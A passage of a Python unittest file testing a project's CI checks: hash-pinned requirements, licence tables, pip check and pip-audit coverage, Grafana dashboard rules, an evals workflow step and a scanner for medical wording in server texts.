"""Tests for scripts/ci-checks.py's feature checks: the hashed feature files in pin-drift, the licence
table (licenses), the audit's file list and the Grafana dashboard rule in text-scan.

Standard library only; no network, no pip-audit or grype run (pip-audit's command line is checked with a
stub; image-scan reads inline grype reports).
"""

import ast
import datetime as dt
import email.message
import importlib.util
import io
import json
import os
import re
import shutil
import subprocess
import tempfile
import unittest
import urllib.parse
from contextlib import redirect_stdout
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(os.path.dirname(HERE))
HASH = "--hash=sha256:" + "a" * 64


def load():
    spec = importlib.util.spec_from_file_location("ci_checks", os.path.join(ROOT, "scripts", "ci-checks.py"))
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def meta(expression=None, license=None, classifiers=()):
    m = email.message.Message()
    if expression:
        m["License-Expression"] = expression
    if license:
        m["License"] = license
    for c in classifiers:
        m["Classifier"] = c
    return m


class FeatureFiles(unittest.TestCase):
    def setUp(self):
        self.cc = load()
        self.tmp = tempfile.mkdtemp(prefix="ci-checks-test-")
        self.addCleanup(lambda: __import__("shutil").rmtree(self.tmp))

    def write(self, name, text):
        path = os.path.join(self.tmp, name)
        with open(path, "w", encoding="utf-8") as f:
            f.write(text)
        return path

    def check(self, files, pins, licenses=None):
        with (
            mock.patch.object(self.cc, "FEATURE_REQUIREMENTS", files),
            mock.patch.object(
                self.cc, "LICENSES", licenses if licenses is not None else {"alpha": "MIT", "beta": "Apache-2.0"}
            ),
            redirect_stdout(io.StringIO()),
        ):
            return self.cc.feature_pin_problems(pins)

    def test_the_repo_files_pass(self):
        with redirect_stdout(io.StringIO()):
            self.assertEqual(self.cc.feature_pin_problems(self.cc.constraints()), [])

    def test_hashed_pins_reads_continued_lines(self):
        path = self.write("r.txt", f"# comment\nalpha==1.0 \\\n    {HASH} \\\n    {HASH}\nBeta_x==2.0b1 {HASH}\n")
        self.assertEqual(self.cc.hashed_pins(path), ({"alpha": "1.0", "beta-x": "2.0b1"}, []))

    def test_unhashed_or_loose_lines_fail(self):
        path = self.write("r.txt", f"alpha==1.0\nbeta>=2 {HASH}\ngamma==1 --hash=md5:abc\n")
        pins, problems = self.cc.hashed_pins(path)
        self.assertEqual(pins, {})
        self.assertEqual(len(problems), 4, problems)  # three bad lines, then "no pins"
        self.assertTrue(problems[-1].endswith(": no pins"))

    def test_a_version_that_differs_from_constraints_fails(self):
        path = self.write("t.txt", f"alpha==1.0 {HASH}\nbeta==2.0 {HASH}\n")
        problems = self.check([(path, False)], {"alpha": "1.1"})
        self.assertEqual(len(problems), 1)
        self.assertIn("alpha==1.0 but constraints.txt pins 1.1", problems[0])

    def test_a_whole_file_must_be_in_constraints(self):
        path = self.write("t.txt", f"alpha==1.0 {HASH}\nbeta==2.0 {HASH}\n")
        problems = self.check([(path, True)], {"alpha": "1.0"})
        self.assertEqual(len(problems), 1)
        self.assertIn("beta==2.0, which constraints.txt does not pin", problems[0])

    def test_two_files_must_agree(self):
        one = self.write("one.txt", f"alpha==1.0 {HASH}\nbeta==2.0 {HASH}\n")
        two = self.write("two.txt", f"alpha==1.1 {HASH}\n")
        problems = self.check([(one, False), (two, False)], {})
        self.assertEqual(len(problems), 1)
        self.assertIn("two.txt pins alpha==1.1 but", problems[0])

    def test_licence_table_must_match_the_pins(self):
        path = self.write("t.txt", f"alpha==1.0 {HASH}\ngamma==3 {HASH}\n")
        problems = self.check([(path, False)], {}, {"alpha": "MIT", "beta": "MIT"})
        self.assertEqual(len(problems), 2, problems)
        self.assertIn("gamma has no reviewed licence in LICENSES", problems[0])
        self.assertIn("LICENSES lists beta, which no feature requirements file pins", problems[1])


class TestPins(unittest.TestCase):
    """pin-drift's rules for config/requirements-test.txt and verify-env's allowance for its packages."""

    def setUp(self):
        self.cc = load()
        self.tmp = tempfile.mkdtemp(prefix="ci-checks-test-")
        self.addCleanup(lambda: __import__("shutil").rmtree(self.tmp))

    def write(self, name, text):
        path = os.path.join(self.tmp, name)
        with open(path, "w", encoding="utf-8") as f:
            f.write(text)
        return path

    def pin_problems(self, test_text, pins, feature_text=None, licenses=None):
        test = self.write("test.txt", test_text)
        features = [(self.write("feature.txt", feature_text), False)] if feature_text else []
        with (
            mock.patch.object(self.cc, "TEST_REQUIREMENTS", test),
            mock.patch.object(self.cc, "FEATURE_REQUIREMENTS", features),
            mock.patch.object(
                self.cc, "TEST_LICENSES", licenses if licenses is not None else {"cov": "Apache-2.0", "hyp": "MPL-2.0"}
            ),
            redirect_stdout(io.StringIO()),
        ):
            return self.cc.test_pin_problems(pins)

    def test_the_repo_file_passes(self):
        with redirect_stdout(io.StringIO()):
            self.assertEqual(self.cc.test_pin_problems(self.cc.constraints()), [])

    def test_clean_test_pins_pass(self):
        self.assertEqual(self.pin_problems(f"cov==1.0 {HASH}\nhyp==2.0 {HASH}\n", {"alpha": "1.0"}), [])

    def test_a_package_constraints_pins_fails(self):
        problems = self.pin_problems(f"cov==1.0 {HASH}\nhyp==2.0 {HASH}\n", {"cov": "1.0"})
        self.assertEqual(len(problems), 1, problems)
        self.assertIn("pins cov, which constraints.txt or a feature file pins too", problems[0])

    def test_a_package_a_feature_file_pins_fails(self):
        problems = self.pin_problems(f"cov==1.0 {HASH}\nhyp==2.0 {HASH}\n", {}, feature_text=f"hyp==2.0 {HASH}\n")
        self.assertEqual(len(problems), 1, problems)
        self.assertIn("pins hyp, which constraints.txt or a feature file pins too", problems[0])

    def test_an_unhashed_pin_fails(self):
        problems = self.pin_problems(f"cov==1.0\nhyp==2.0 {HASH}\n", {})
        self.assertTrue(problems)

    def test_licence_table_must_match_the_test_pins(self):
        problems = self.pin_problems(f"cov==1.0 {HASH}\ngamma==3 {HASH}\n", {})
        self.assertEqual(len(problems), 2, problems)
        self.assertIn("gamma has no reviewed licence in TEST_LICENSES", problems[0])
        self.assertIn("TEST_LICENSES lists hyp", problems[1])

    def verify_env(self, freeze_lines):
        test = self.write("test.txt", f"cov==1.0 {HASH}\n")
        ref = "r" * 40
        freeze = [f"garmin-mcp @ {self.cc.UPSTREAM_URL.format(ref=ref)}", "alpha==1.0"] + freeze_lines
        out = io.StringIO()
        with (
            mock.patch.object(self.cc, "TEST_REQUIREMENTS", test),
            mock.patch.object(self.cc, "constraints", lambda: {"alpha": "1.0"}),
            mock.patch.object(self.cc, "read", lambda path, real=self.cc.read: real(path) if path == test else ""),
            mock.patch.object(self.cc, "dockerfile_ref", lambda text: ref),
            mock.patch.object(self.cc, "EXPECTED_CONFLICTS", []),
            mock.patch.object(self.cc, "pip_output", lambda *a: freeze if a[0] == "freeze" else []),
            redirect_stdout(out),
        ):
            code = self.cc.cmd_verify_env(mock.Mock(freeze=None))
        return code, out.getvalue()

    def image_env(self, freeze_lines):
        """cmd_verify_env on an image's package list (--freeze alone: the image has no pip to run pip check)."""
        ref = "r" * 40
        path = self.write(
            "freeze.txt",
            "\n".join([f"garmin-mcp @ {self.cc.UPSTREAM_URL.format(ref=ref)}", "alpha==1.0"] + freeze_lines) + "\n",
        )
        out = io.StringIO()
        with (
            mock.patch.object(self.cc, "constraints", lambda: {"alpha": "1.0"}),
            mock.patch.object(self.cc, "read", lambda p, real=self.cc.read: real(p) if p == path else ""),
            mock.patch.object(self.cc, "dockerfile_ref", lambda text: ref),
            redirect_stdout(out),
        ):
            code = self.cc.cmd_verify_env(mock.Mock(freeze=path))
        return code, out.getvalue()

    def test_an_image_list_passes_without_pip_check(self):
        code, out = self.image_env([])
        self.assertEqual(code, 0, out)
        self.assertIn("no pip check (the image has no pip)", out)
        self.assertNotIn("NOTE", out)

    def test_an_image_must_not_hold_pip_setuptools_or_wheel(self):
        for name in ("pip", "setuptools", "wheel"):
            with self.subTest(name=name):
                code, out = self.image_env([f"{name}==26.0"])
                self.assertEqual(code, 1, out)
                self.assertIn(f"{name}==26.0 is in the image: the Dockerfile must remove it", out)

    def test_a_live_environment_keeps_its_pip(self):
        code, out = self.verify_env(["pip==26.0"])
        self.assertEqual(code, 0, out)

    def test_verify_env_accepts_a_test_package_at_its_pin(self):
        code, out = self.verify_env(["cov==1.0"])
        self.assertEqual(code, 0, out)
        self.assertIn("(1 test-only)", out)

    def test_verify_env_refuses_a_test_package_at_another_version(self):
        code, out = self.verify_env(["cov==1.1"])
        self.assertEqual(code, 1, out)
        self.assertIn("cov==1.1 is installed but not pinned by constraints.txt", out)

    def pip_check(self, lines):
        """cmd_verify_env on a fitting freeze and these `pip check` lines, with the real EXPECTED_CONFLICTS."""
        test = self.write("test.txt", f"cov==1.0 {HASH}\n")
        ref = "r" * 40
        freeze = [f"garmin-mcp @ {self.cc.UPSTREAM_URL.format(ref=ref)}", "alpha==1.0"]
        out = io.StringIO()
        with (
            mock.patch.object(self.cc, "TEST_REQUIREMENTS", test),
            mock.patch.object(self.cc, "constraints", lambda: {"alpha": "1.0"}),
            mock.patch.object(self.cc, "read", lambda path, real=self.cc.read: real(path) if path == test else ""),
            mock.patch.object(self.cc, "dockerfile_ref", lambda text: ref),
            mock.patch.object(self.cc, "pip_output", lambda *a: freeze if a[0] == "freeze" else lines),
            redirect_stdout(out),
        ):
            code = self.cc.cmd_verify_env(mock.Mock(freeze=None))
        return code, out.getvalue()

    MCP_CONFLICT = "garmin-mcp 0.1.0 has requirement mcp<2,>=1.28.1, but you have mcp 2.3.0."
    GARMINCONNECT_CONFLICT = "garmin-mcp 0.1.0 has requirement garminconnect==0.3.2, but you have garminconnect {}."

    def test_the_two_deliberate_conflicts_pass(self):
        """Upstream caps mcp<2 and requires garminconnect==0.3.2; the image runs mcp 2.x and a later
        garminconnect on purpose (constraints.txt says why)."""
        for version in ("0.3.21", "0.3.5", "0.3.9", "0.3.10", "0.3.100"):
            with self.subTest(version=version):
                code, out = self.pip_check([self.MCP_CONFLICT, self.GARMINCONNECT_CONFLICT.format(version)])
                self.assertEqual(code, 0, out)
                self.assertIn("2 pip check lines", out)
                self.assertNotIn("NOTE", out)

    def test_any_other_conflict_fails(self):
        cases = (
            self.GARMINCONNECT_CONFLICT.format("0.3.4"),  # still open to PYSEC-2026-3467 (fixed in 0.3.5)
            self.GARMINCONNECT_CONFLICT.format("0.4.0"),  # a new minor line is a decision of its own
            self.GARMINCONNECT_CONFLICT.format("0.3.21") + " extra",
            "garmin-mcp 0.1.0 has requirement garminconnect==0.3.3, but you have garminconnect 0.3.21.",
            "other 1.0 has requirement garminconnect==0.3.2, but you have garminconnect 0.3.21.",
            "garmin-mcp 0.1.0 has requirement requests==2.33.0, but you have requests 2.34.0.",
        )
        for line in cases:
            with self.subTest(line=line):
                code, out = self.pip_check([self.MCP_CONFLICT, line])
                self.assertEqual(code, 1, out)
                self.assertIn(f"pip check: unexpected: {line}", out)

    def test_a_conflict_that_is_gone_is_a_note(self):
        code, out = self.pip_check([self.MCP_CONFLICT])  # upstream moved to a newer garminconnect
        self.assertEqual(code, 0, out)
        self.assertIn("NOTE: the deliberate conflict", out)
        self.assertIn("garminconnect", out)


class PipCheck(unittest.TestCase):
    """pip-check: `pip check` in a venv with the history, test or eval packages on top of the image's."""

    TOKENIZERS = "tokenizers 0.23.3 requires huggingface-hub, which is not installed."
    LANGSMITH = "langsmith 0.15.0 requires orjson, which is not installed."
    MCP = "garmin-mcp 0.1.0 has requirement mcp<2,>=1.28.1, but you have mcp 2.3.0."
    GARMINCONNECT = "garmin-mcp 0.1.0 has requirement garminconnect==0.3.2, but you have garminconnect 0.3.21."
    UUID_UTILS = "langsmith 0.14.17 has requirement uuid-utils<1.0,>=0.12.0, but you have uuid-utils 1.2.0."

    def setUp(self):
        self.cc = load()

    def run_check(self, stdout, returncode=1, stderr=""):
        calls = []

        def run(cmd, **kw):
            calls.append(cmd)
            return mock.Mock(returncode=returncode, stdout=stdout, stderr=stderr)

        out = io.StringIO()
        with mock.patch.object(self.cc.subprocess, "run", run), redirect_stdout(out):
            code = self.cc.cmd_pip_check(mock.Mock())
        self.assertEqual(calls[0][1:4], ["-m", "pip", "check"])
        return code, out.getvalue()

    def test_the_deliberate_lines_pass(self):
        code, out = self.run_check("\n".join([self.TOKENIZERS, self.LANGSMITH, self.GARMINCONNECT, self.MCP]) + "\n")
        self.assertEqual(code, 0, out)
        self.assertIn("4 pip check lines, 4 of them deliberate", out)

    def test_no_broken_requirements_passes(self):
        code, out = self.run_check("No broken requirements found.\n", returncode=0)
        self.assertEqual(code, 0, out)
        self.assertIn("0 pip check lines", out)

    def test_a_capped_dependency_fails(self):
        # langsmith 0.14 caps uuid-utils<1.0; Dependabot's uuid-utils 1.x passed CI before this check.
        code, out = self.run_check("\n".join([self.TOKENIZERS, self.UUID_UTILS, self.GARMINCONNECT, self.MCP]))
        self.assertEqual(code, 1, out)
        self.assertIn(f"pip check: unexpected: {self.UUID_UTILS}", out)
        self.assertIn("pip-check: FAIL", out)

    def test_tokenizers_line_is_exact(self):
        for line in (
            "tokenizers 0.23.3 requires numpy, which is not installed.",
            "other 1.0 requires huggingface-hub, which is not installed.",
            "tokenizers 0.23.3 has requirement huggingface-hub<2, but you have huggingface-hub 2.0.",
        ):
            with self.subTest(line=line):
                code, out = self.run_check(line + "\n")
                self.assertEqual(code, 1, out)

    def test_langsmith_line_is_exact(self):
        """orjson is left out on purpose (scripts/lock.py); only langsmith may miss it, and only miss it."""
        for line in (
            "langsmith 0.15.0 requires zstandard, which is not installed.",
            "other 1.0 requires orjson, which is not installed.",
            "langsmith 0.15.0 has requirement orjson>=3.11, but you have orjson 3.9.0.",
        ):
            with self.subTest(line=line):
                code, out = self.run_check(line + "\n")
                self.assertEqual(code, 1, out)

    def test_pip_failing_without_a_report_fails(self):
        code, out = self.run_check("", returncode=1, stderr="No module named pip\n")
        self.assertEqual(code, 1, out)
        self.assertIn("no report: No module named pip", out)

    def test_verify_env_does_not_take_the_tokenizers_line(self):
        for line in (self.TOKENIZERS, self.LANGSMITH):
            self.assertFalse(any(p.match(line) for p in self.cc.EXPECTED_CONFLICTS), line)

    def test_ci_the_live_eval_workflow_and_the_local_run_all_run_it_in_the_extra_venvs(self):
        def text(*parts):
            with open(os.path.join(ROOT, *parts), encoding="utf-8") as f:
                return f.read()

        ci = text(".github", "workflows", "ci.yml")
        for venv in ("venv-history", "venv-evals"):
            self.assertIn(f'"$RUNNER_TEMP/{venv}/bin/python" -B scripts/ci-checks.py pip-check', ci)
        # The live-eval workflow installs exactly what ci.yml's evals-offline job does, and checks it before the run.
        evals = text(".github", "workflows", "evals.yml")
        check = '"$RUNNER_TEMP/venv-evals/bin/python" -B scripts/ci-checks.py pip-check'
        self.assertIn(check, evals)
        self.assertLess(evals.index("-r config/requirements-history.txt"), evals.index(check))
        self.assertLess(evals.index(check), evals.index("name: Live run"))
        local = text("scripts", "ci-local.sh")
        for name, venv in (("pip-check-history", "HISTORYV"), ("pip-check-evals", "EVALS")):
            with self.subTest(step=name):
                self.assertIn(f'step {name} "${venv}/bin/python" -B scripts/ci-checks.py pip-check', local)
                self.assertIn(f'skip {name} "no ', local)


class EvalsJudgeEngine(unittest.TestCase):
    """evals.yml's judge-engine suite, run as GitHub runs a step (bash -eo pipefail) with a stub scripts/evals.sh:
    whatever rejudge and label selftest exit with, summary.md is written and the judged folder is copied into the
    uploaded run folder (1.3.1 review)."""

    STUB = """#!/bin/bash
case "$1" in
  rejudge) mkdir -p evals/judge/engine; echo '{"verdict": "yes"}' >evals/judge/engine/grades.jsonl; exit "$STUB_REJUDGE" ;;
  label) echo "selftest: obeys_injection 12/14 FAIL"; exit "$STUB_SELFTEST" ;;
esac
exit 99
"""

    @staticmethod
    def block():
        with open(os.path.join(ROOT, ".github", "workflows", "evals.yml"), encoding="utf-8") as f:
            lines = f.read().splitlines()
        start = lines.index('          if [ "$SUITE" = judge-engine ]; then')
        end = lines.index("          fi", start)
        return "\n".join(line[10:] for line in lines[start : end + 1]) + "\n"

    def run_step(self, rejudge, selftest):
        bash = shutil.which("bash") or "/bin/bash"
        with tempfile.TemporaryDirectory() as tmp:
            os.makedirs(os.path.join(tmp, "scripts"))
            stub = os.path.join(tmp, "scripts", "evals.sh")
            with open(stub, "w", encoding="utf-8") as f:
                f.write(self.STUB)
            os.chmod(stub, 0o755)
            step = os.path.join(tmp, "step.sh")
            with open(step, "w", encoding="utf-8") as f:
                f.write(self.block())
            env = {"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "SUITE": "judge-engine", "MAX_USD": "1"}
            env.update(RUN_ID="gh-1-1", STUB_REJUDGE=str(rejudge), STUB_SELFTEST=str(selftest))
            proc = subprocess.run(
                [bash, "--noprofile", "--norc", "-eo", "pipefail", step], cwd=tmp, env=env, capture_output=True
            )
            out = os.path.join(tmp, "evals", "runs", "gh-1-1")
            copied = os.path.isfile(os.path.join(out, "engine", "grades.jsonl"))
            summary = os.path.join(out, "summary.md")
            text = open(summary, encoding="utf-8").read() if os.path.isfile(summary) else None
            return proc.returncode, copied, text

    def test_the_judged_folder_and_the_summary_are_kept_whatever_the_exit_codes(self):
        for rejudge, selftest, code in ((0, 0, 0), (0, 1, 1), (0, 2, 2), (1, 0, 1), (3, 1, 3)):
            with self.subTest(rejudge=rejudge, selftest=selftest):
                returncode, copied, summary = self.run_step(rejudge, selftest)
                self.assertEqual(returncode, code)
                self.assertTrue(copied, "the judged folder is in the uploaded run folder")
                self.assertIsNotNone(summary)
                self.assertIn("selftest: obeys_injection 12/14 FAIL", summary)
                self.assertEqual(summary.startswith(f"rejudge exited {rejudge} "), rejudge != 0)


class Licenses(unittest.TestCase):
    def setUp(self):
        self.cc = load()

    def test_ids_and_families(self):
        self.assertEqual(self.cc.license_ids("MPL-2.0 AND (Apache-2.0 OR MIT)"), {"mpl-2.0", "apache-2.0", "mit"})
        self.assertEqual(self.cc.metadata_families(meta("LGPL-3.0-only")), {"lgpl"})
        self.assertEqual(self.cc.metadata_families(meta(license="Modified BSD License")), {"bsd"})
        self.assertEqual(
            self.cc.metadata_families(
                meta(classifiers=["License :: OSI Approved :: Apache Software License", "Topic :: Permit"])
            ),
            {"apache"},
        )
        self.assertEqual(self.cc.metadata_families(meta(license="GNU General Public License v3")), {"gpl"})
        self.assertEqual(self.cc.metadata_families(meta()), set())

    def run_cmd(self, licenses, installed):
        import importlib.metadata as md

        def distribution(name):
            if name not in installed:
                raise md.PackageNotFoundError(name)
            return mock.Mock(metadata=installed[name])

        out = io.StringIO()
        with (
            mock.patch.object(self.cc, "LICENSES", licenses),
            mock.patch.object(md, "distribution", distribution),
            redirect_stdout(out),
        ):
            code = self.cc.cmd_licenses(None)
        return code, out.getvalue()

    def test_the_repo_table_passes(self):
        code, out = self.run_cmd(self.cc.LICENSES, {})
        self.assertEqual(code, 0, out)
        self.assertEqual(self.cc.LICENSES["protobuf"], "BSD-3-Clause")

    def test_a_licence_outside_the_allowed_set_fails(self):
        code, out = self.run_cmd({"alpha": "GPL-3.0-only"}, {})
        self.assertEqual(code, 1)
        self.assertIn("alpha: licence gpl-3.0-only is neither allowed nor a reviewed exception", out)

    def test_installed_metadata_that_disagrees_fails(self):
        code, out = self.run_cmd(
            {"alpha": "MIT", "beta": "Apache-2.0"}, {"alpha": meta("AGPL-3.0-only"), "beta": meta(license="Apache 2.0")}
        )
        self.assertEqual(code, 1)
        self.assertIn("alpha: the installed metadata declares agpl", out)
        self.assertNotIn("beta:", out.replace("reviewed exception", ""))


class Audit(unittest.TestCase):
    @staticmethod
    def stub(seen, codes=None, vulns=None):
        def run(cmd, check=False):
            seen.append(cmd)
            i = len(seen) - 1
            dep = {"name": f"x{i}", "version": "1", "vulns": (vulns or {}).get(i, [])}
            with open(cmd[cmd.index("--output") + 1], "w", encoding="utf-8") as f:
                json.dump({"dependencies": [dep]}, f)
            return mock.Mock(returncode=(codes or {}).get(i, 0))

        return run

    def audit(self, cc, run):
        out = io.StringIO()
        with (
            mock.patch.object(cc.subprocess, "run", run),
            mock.patch.object(cc, "AUDIT_IGNORES", ()),
            redirect_stdout(out),
        ):
            code = cc.cmd_audit(None)
        return code, out.getvalue()

    def test_pip_audit_reads_constraints_the_feature_and_test_files_one_run_each(self):
        """pip-audit refuses to mix the unhashed constraints.txt with the hash-pinned feature and test
        files in one run ("does not contain a hash"), so each file is a run of its own."""
        cc = load()
        seen, lock_files = [], []

        def run(cmd, check=False):
            path = cmd[cmd.index("--requirement") + 1]
            if os.path.basename(path) == "uv-lock-requirements.txt":
                lock_files.append(cc.read(path))  # read while the run's folder is still there
            return self.stub(seen)(cmd, check)

        code, _ = self.audit(cc, run)
        self.assertEqual(code, 0)
        files = [[c[i + 1] for i, a in enumerate(c) if a == "--requirement"] for c in seen]
        # The last run is uv.lock's packages, from a file written for it (security review X13).
        self.assertEqual(os.path.basename(files[-1][0]), "uv-lock-requirements.txt")
        pins = lock_files[0].splitlines()
        self.assertEqual(pins, cc.uv_lock_pins(cc.read(cc.UV_LOCK)))
        for name in ("colorama", "pywin32", "tzdata", "garminconnect", "mcp"):
            self.assertTrue([p for p in pins if p.startswith(name + "==")], name)
        self.assertFalse([p for p in pins if p.startswith("coach-mcp-for-garmin==")])  # the project is not on PyPI
        self.assertEqual(
            [[os.path.relpath(f, ROOT) for f in run] for run in files[:-1]],
            [
                ["constraints.txt"],
                ["config/requirements-telemetry.txt"],
                ["config/requirements-history.txt"],
                ["config/requirements-test.txt"],
                [".github/ci-requirements.txt"],
                ["evals/requirements.txt"],
                ["scripts/lock-tools.txt"],
                ["config/requirements-build.txt"],
                ["lab/cloud/requirements-notebook.txt"],
                ["config/requirements-fuzz.txt"],
            ],
        )

    def test_an_unreadable_lock_fails_the_audit(self):
        cc = load()
        self.assertRaises(ValueError, cc.uv_lock_pins, "version = 1\n")
        seen = []
        with mock.patch.object(cc, "UV_LOCK", os.path.join(ROOT, "missing-uv.lock")):
            code, out = self.audit(cc, self.stub(seen))
        self.assertEqual(code, 1)
        self.assertIn("uv.lock: not audited", out)
        self.assertEqual(len(seen), len(cc.audit_files()))  # the files still run

    def test_every_pinned_requirements_file_is_audited(self):
        """A file of `name==version` pins that git tracks is audited, unless constraints.txt pins all of it at
        the same versions (the image's hashed core file and Garmin's key client, which verify-env holds to it).
        The CI tools, the eval harness, the lock tools, the image's build backends and the lab notebook were
        once left out (scan F2-02); the fuzz job's atheris came in with the job."""
        cc = load()
        tracked = subprocess.run(
            ["git", "ls-files", "-z", "*.txt"], cwd=ROOT, capture_output=True, text=True, check=True
        ).stdout.split("\0")
        pin = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]*==", re.M)
        pinned = set()
        for rel in filter(None, tracked):
            with open(os.path.join(ROOT, rel), encoding="utf-8") as f:
                if pin.search(f.read()):
                    pinned.add(rel)
        audited = {os.path.relpath(path, ROOT) for path in cc.audit_files()}
        covered = {"config/requirements-core.txt", "config/garmin-key-client.txt"}
        self.assertEqual(pinned - audited, covered)

        def pins_of(path):
            found = re.findall(r"^([A-Za-z0-9][A-Za-z0-9._-]*)==([^\s\\;#]+)", cc.read(path), re.M)
            return {re.sub(r"[-_.]+", "-", name).lower(): version for name, version in found}

        want = pins_of(cc.CONSTRAINTS)
        for rel in sorted(covered):
            with self.subTest(rel):
                own = pins_of(os.path.join(ROOT, rel))
                self.assertTrue(own)
                self.assertEqual({name: v for name, v in own.items() if want.get(name) != v}, {})

    def test_no_advisory_is_skipped(self):
        """PYSEC-2026-3467 (garminconnect 0.3.4 and older) was skipped until 1.2.1; the pin of 1.2.2 closes it,
        so the audit has no exception left and that advisory would fail it like any other."""
        cc = load()
        self.assertEqual(tuple(cc.AUDIT_IGNORES), ())
        vuln = {
            "id": "PYSEC-2026-3467",
            "aliases": ["CVE-2026-54447", "GHSA-wjhr-76vg-2hvc"],
            "fix_versions": ["0.3.5"],
        }
        out = io.StringIO()
        with (
            mock.patch.object(cc.subprocess, "run", self.stub([], codes={0: 1}, vulns={0: [vuln]})),
            redirect_stdout(out),
        ):
            code = cc.cmd_audit(None)
        self.assertEqual(code, 1)
        self.assertIn("known vulnerability: x0 1: PYSEC-2026-3467", out.getvalue())

    def test_a_reviewed_exception_is_used_dated_and_removed_when_stale(self):
        cc = load()
        vuln = {"id": "PYSEC-0000-1", "aliases": ["CVE-0000-1"], "fix_versions": []}

        def audit(ignores, vulns):
            out = io.StringIO()
            with (
                mock.patch.object(cc.subprocess, "run", self.stub([], vulns=vulns)),
                mock.patch.object(cc, "AUDIT_IGNORES", ignores),
                redirect_stdout(out),
            ):
                return cc.cmd_audit(None), out.getvalue()

        code, out = audit((("CVE-0000-1", "2999-01-01", "reviewed"),), {0: [vuln]})
        self.assertEqual(code, 0, out)
        self.assertIn("reviewed exception CVE-0000-1", out)
        code, out = audit((("CVE-0000-1", "2000-01-01", "reviewed"),), {0: [vuln]})
        self.assertEqual(code, 1, out)
        self.assertIn("passed its review date 2000-01-01", out)
        code, out = audit((("CVE-0000-1", "2999-01-01", "reviewed"),), {})
        self.assertEqual(code, 1, out)
        self.assertIn("matches no finding any more: remove it from AUDIT_IGNORES", out)

    def test_any_failed_run_or_finding_fails_the_step(self):
        cc = load()
        code, out = self.audit(cc, self.stub([], codes={1: 1}))
        self.assertEqual(code, 1)
        self.assertIn("requirements-telemetry.txt", out)
        vuln = {"id": "PYSEC-0000-1", "aliases": [], "fix_versions": ["2"]}
        code, out = self.audit(cc, self.stub([], codes={2: 1}, vulns={2: [vuln]}))
        self.assertEqual(code, 1)
        self.assertIn("known vulnerability: x2 1: PYSEC-0000-1", out)


class Dashboards(unittest.TestCase):
    def setUp(self):
        self.cc = load()

    def test_the_repo_dashboard_passes(self):
        path = os.path.join(ROOT, "dashboards", "grafana", "coach-mcp.json")
        with open(path, encoding="utf-8") as f:
            self.assertEqual(self.cc.dashboard_problems("dashboards/grafana/coach-mcp.json", f.read()), [])

    def test_stack_address_and_real_uids_fail(self):
        text = json.dumps(
            {
                "uid": None,
                "panels": [
                    {"datasource": {"uid": "${DS_PROMETHEUS}"}},
                    {"datasource": {"uid": "grafanacloud-prom"}},
                    {"links": [{"url": "https://example.grafana.net/d/x"}]},
                    {"targets": [{"datasource": {"uid": 12}}]},
                ],
            },
            indent=1,
        )
        problems = self.cc.dashboard_problems("dashboards/grafana/x.json", text)
        self.assertEqual(len(problems), 3, problems)
        self.assertTrue(any("grafana.net" in p for p in problems))
        self.assertTrue(any("'grafanacloud-prom'" in p for p in problems))
        self.assertTrue(any(": 12" in p for p in problems))

    def test_broken_json_fails(self):
        self.assertIn("not valid JSON", self.cc.dashboard_problems("dashboards/grafana/x.json", "{")[0])

    def test_text_scan_applies_the_rule_to_dashboards_only(self):
        files = {
            "dashboards/grafana/a.json": '{"uid": "abc"}',
            "docs/a.json": '{"uid": "abc"}',
            "dashboards/grafana/sub/b.json": '{"uid": "abc"}',
        }
        tmp = tempfile.mkdtemp(prefix="ci-checks-scan-")
        self.addCleanup(lambda: __import__("shutil").rmtree(tmp))
        for rel, text in files.items():
            os.makedirs(os.path.dirname(os.path.join(tmp, rel)), exist_ok=True)
            with open(os.path.join(tmp, rel), "w", encoding="utf-8") as f:
                f.write(text)
        out = io.StringIO()
        with (
            mock.patch.object(self.cc, "ROOT", tmp),
            mock.patch.object(self.cc, "git_files", lambda: sorted(files)),
            redirect_stdout(out),
        ):
            self.assertEqual(self.cc.cmd_text_scan(None), 1)
        self.assertEqual(out.getvalue().count("a uid that is not"), 1)
        self.assertIn("dashboards/grafana/a.json", out.getvalue())


def daily_status_constants(*names):
    """The string constants `names` of ext/daily_status.py, read from its source (no import of ext/)."""
    with open(os.path.join(ROOT, "ext", "daily_status.py"), encoding="utf-8") as f:
        tree = ast.parse(f.read())
    found = {}
    for node in tree.body:
        if isinstance(node, ast.Assign) and isinstance(node.value, ast.Constant):
            for target in node.targets:
                if isinstance(target, ast.Name) and target.id in names:
                    found[target.id] = node.value.value
    return [found[name] for name in names]


class Claims(unittest.TestCase):
    """claims: no medical or diagnosis wording in the texts the server sends; negations, referrals and the
    allowlist pass."""

    def setUp(self):
        self.cc = load()

    def run_claims(self, files):
        tmp = tempfile.mkdtemp(prefix="ci-checks-claims-")
        self.addCleanup(shutil.rmtree, tmp)
        for rel, text in files.items():
            os.makedirs(os.path.dirname(os.path.join(tmp, rel)), exist_ok=True)
            with open(os.path.join(tmp, rel), "w", encoding="utf-8") as f:
                f.write(text)
        out = io.StringIO()
        with (
            mock.patch.object(self.cc, "ROOT", tmp),
            mock.patch.object(self.cc, "git_files", lambda: sorted(files)),
            redirect_stdout(out),
        ):
            code = self.cc.cmd_claims(None)
        return code, out.getvalue()

    def test_the_repository_passes(self):
        out = io.StringIO()
        with redirect_stdout(out):
            self.assertEqual(self.cc.cmd_claims(None), 0, out.getvalue())

    def test_a_planted_word_fails_wherever_the_server_sends_it(self):
        code, out = self.run_claims(
            {
                "ext/tool.py": (
                    "def register(app):\n"
                    "    @app.tool()\n"
                    "    def get_x():\n"
                    '        """Flags an abnormal resting heart rate."""\n'
                    "\n"
                    'ERR = f"{1} looks like a diagnosis"\n'
                    'ADVICE = ("Lower your injury-risk "\n'
                    '          "score today.")\n'
                ),
                "ext/tests/test_tool.py": 'TEXT = "abnormal"\n',
                "ext/history_sql/a.sql": "-- abnormal\n",
                "recipes/coach-project/instructions.md": "# Coach\n\nTake ibuprofen before a long run.\n",
                "docs/a.md": "abnormal\n",
            }
        )
        self.assertEqual(code, 1, out)
        self.assertIn("ext/tool.py:4: 'abnormal' (diagnosis)", out)
        self.assertIn("ext/tool.py:6: 'diagnosis' (diagnosis)", out)
        self.assertIn("ext/tool.py:7: 'injury-risk' (injury risk)", out)
        self.assertIn("recipes/coach-project/instructions.md:3: 'ibuprofen' (clinical action)", out)
        for skipped in ("test_tool.py", "a.sql", "docs/a.md"):
